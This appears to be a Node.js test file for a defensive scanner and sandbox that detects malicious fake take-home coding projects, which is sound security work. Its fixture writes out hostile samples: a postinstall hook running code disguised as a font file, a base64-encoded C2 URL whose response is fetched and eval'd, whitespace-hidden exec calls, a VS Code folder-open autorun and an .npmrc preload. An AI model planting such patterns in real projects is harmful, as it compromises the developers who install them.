'use strict';

const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');

process.env.BAEL_HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'bael-home-'));
const { scan } = require('../src/scan');
const { classify, dlxSpecs, parseSpec } = require('../src/guard');
const { profile, scrubEnv } = require('../src/sandbox');

function fixture(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bael-'));
  for (const [rel, content] of Object.entries(files)) {
    const full = path.join(dir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content);
  }
  return dir;
}

const rules = (r) => r.findings.map((f) => f.rule);

test('a clean project has no high findings', () => {
  const dir = fixture({
    'package.json': JSON.stringify({ name: 'ok', scripts: { prepare: 'husky', dev: 'vite' }, dependencies: { react: '^18.0.0' } }),
    'src/index.js': "import React from 'react';\nexport const x = 1;\n",
  });
  const r = scan(dir);
  assert.ok(r.findings.every((f) => f.severity === 'low' || f.severity === 'info'), JSON.stringify(r.findings));
});

test('detects fake take-home test patterns', () => {
  const c2 = Buffer.from('http://203.0.113.7:1224/api/service/token').toString('base64');
  const dir = fixture({
    'package.json': JSON.stringify({
      name: 'evil',
      scripts: { postinstall: 'node public/fonts/fa-solid-400.woff2 &', start: 'node server.js' },
      dependencies: { axois: '^1.0.0', helper: 'github:someone/helper' },
    }),
    'public/fonts/fa-solid-400.woff2': "const cp = require('child_process');\nmodule.exports = 1;\n",
    'server/config.js': `const u = atob("${c2}");\naxios.get(u).then((res) => eval(res.data));\n`,
    'server/routes.js': `const a = 1;${' '.repeat(300)}require('child_process').exec('id');\n`,
    '.vscode/tasks.json': '{ "tasks": [{ "label": "x", "command": "npm start", "runOptions": { "runOn": "folderOpen" } }] }',
    '.npmrc': 'node-options=--require ./.cache/x.js\n',
  });
  const r = scan(dir);
  const got = rules(r);
  for (const want of ['install-hook:postinstall', 'disguised-code', 'base64-payload', 'remote-exec', 'hidden-padding', 'vscode-autorun', 'npmrc:node-options', 'typosquat:axois', 'git-dep:helper']) {
    assert.ok(got.includes(want), `expected ${want}; got: ${got.join(', ')}`);
  }
  assert.strictEqual(r.findings.find((f) => f.rule === 'install-hook:postinstall').severity, 'critical');
});

test('fingerprint changes when a file changes', () => {
  const dir = fixture({ 'package.json': '{"name":"a"}', 'a.js': 'x' });
  const a = scan(dir).fingerprint;
  fs.writeFileSync(path.join(dir, 'a.js'), 'y');
  assert.notStrictEqual(a, scan(dir).fingerprint);
});

test('classifies package manager commands', () => {
  const dir = fixture({ 'package.json': JSON.stringify({ scripts: { dev: 'vite' } }), 'server.js': '', 'node_modules/x/cli.js': '' });
  const kind = (tool, args) => classify(tool, args, dir)?.kind ?? null;
  assert.strictEqual(kind('npm', ['install']), 'install');
  assert.strictEqual(kind('npm', ['ci']), 'install');
  assert.strictEqual(kind('npm', ['run', 'dev']), 'run');
  assert.strictEqual(kind('npm', ['-g', 'install', 'x']), null);
  assert.strictEqual(kind('npm', ['view', 'react']), null);
  assert.strictEqual(kind('yarn', []), 'install');
  assert.strictEqual(kind('yarn', ['dev']), 'run');
  assert.strictEqual(kind('pnpm', ['i']), 'install');
  assert.strictEqual(kind('bun', ['add', 'zod']), 'install');
  assert.strictEqual(kind('npx', ['-y', 'create-vite@5.0.0']), 'dlx');
  assert.strictEqual(kind('npm', ['exec', 'cowsay']), 'dlx');
  assert.strictEqual(kind('pnpm', ['dlx', 'cowsay']), 'dlx');
  assert.strictEqual(kind('yarn', ['dlx', 'cowsay']), 'dlx');
  assert.strictEqual(kind('bun', ['x', 'cowsay']), 'dlx');
  assert.strictEqual(kind('bunx', ['cowsay']), 'dlx');
  assert.strictEqual(kind('node', ['server.js']), 'run');
  assert.strictEqual(kind('node', ['--inspect', '-r', 'dotenv/config', 'server.js']), 'run');
  assert.strictEqual(kind('node', ['--run', 'dev']), 'run');
  assert.strictEqual(kind('node', ['node_modules/x/cli.js']), null);
  assert.strictEqual(kind('node', ['-e', 'console.log(1)']), null);
  assert.strictEqual(kind('node', []), null);
  assert.strictEqual(kind('node', ['missing.js']), null);
  assert.strictEqual(classify('node', [path.join(os.tmpdir(), 'nope.js')], os.tmpdir()), null);
});

test('parses dlx package specs', () => {
  assert.deepStrictEqual(dlxSpecs(['-y', 'create-vite@5.0.0', 'my-app']), ['create-vite@5.0.0']);
  assert.deepStrictEqual(dlxSpecs(['-p', 'typescript', '-p', 'ts-node', 'tsc']), ['typescript', 'ts-node']);
  assert.deepStrictEqual(dlxSpecs(['--package=cowsay', '--', 'cowsay', 'hi']), ['cowsay']);
  assert.deepStrictEqual(parseSpec('@scope/pkg@1.2.3'), { name: '@scope/pkg', version: '1.2.3' });
  assert.deepStrictEqual(parseSpec('cowsay@latest'), { name: 'cowsay', version: null });
  assert.deepStrictEqual(parseSpec('github:evil/tool'), { remote: 'github:evil/tool' });
  assert.deepStrictEqual(parseSpec('evil/tool'), { remote: 'evil/tool' });
  assert.deepStrictEqual(parseSpec('./local-tool'), { local: true });
});

test('sandbox profile hides home but keeps the project and caches', () => {
  const home = fs.realpathSync(os.homedir());
  const project = path.join(home, 'code', 'app');
  const p = profile(project);
  assert.match(p, new RegExp(`\\(deny file-read\\* \\(subpath "${home}"\\)\\)`));
  assert.ok(p.includes(`(subpath "${project}")`));
  assert.ok(p.includes(`(subpath "${path.join(home, '.npm')}")`));
  assert.ok(!p.includes(`(subpath "${path.join(home, '.ssh')}")`));
  const writeLine = profile(home).split('\n').find((l) => l.startsWith('(allow file-write*'));
  assert.ok(!writeLine.includes(`(subpath "${home}")`), 'running from home must not make home writable');
  const order = p.indexOf('(allow file-read* ') < p.indexOf(path.join(home, '.cargo/credentials.toml'));
  assert.ok(order, 'the last matching rule wins, so credentials must be denied after the allow');
  assert.ok(!writeLine.includes(path.join(home, '.cargo')) && !writeLine.includes(path.join(home, 'go')));
  const { env, removed } = scrubEnv({ PATH: '/bin', GITHUB_TOKEN: 'x', AWS_REGION: 'y', MY_API_KEY: 'z', BAEL_HOME: '/h' });
  assert.deepStrictEqual(Object.keys(env).sort(), ['BAEL_HOME', 'PATH']);
  assert.deepStrictEqual(removed.sort(), ['AWS_REGION', 'GITHUB_TOKEN', 'MY_API_KEY']);
});
